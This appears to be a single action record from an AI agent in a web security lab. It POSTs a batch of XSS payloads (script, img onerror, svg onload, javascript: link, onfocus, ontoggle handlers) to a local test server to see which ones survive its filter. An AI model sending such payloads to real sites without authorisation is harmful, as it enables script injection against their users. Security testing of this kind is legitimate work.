# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, check response for each payload keyword survival","directly_call_identifier":"batch_payload_filter_probe","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","method":"POST","post-params":"solution=\u003e\u003cscript\u003ealert('XSS')\u003c/script\u003e||IMG\u003e\u003cimg src=x onerror=alert('XSS')\u003e||SVG\u003e\u003csvg onload=alert('XSS')\u003e||A\u003e\u003ca href=\"javascript:alert('XSS')\"\u003eclick\u003c/a\u003e||INPUT\u003e\u003cinput autofocus onfocus=alert('XSS')\u003e||DETAILS\u003e\u003cdetails open ontoggle=alert('XSS')\u003e","timeout":10,"url":"http://127.0.0.1:32850/page"}}
```

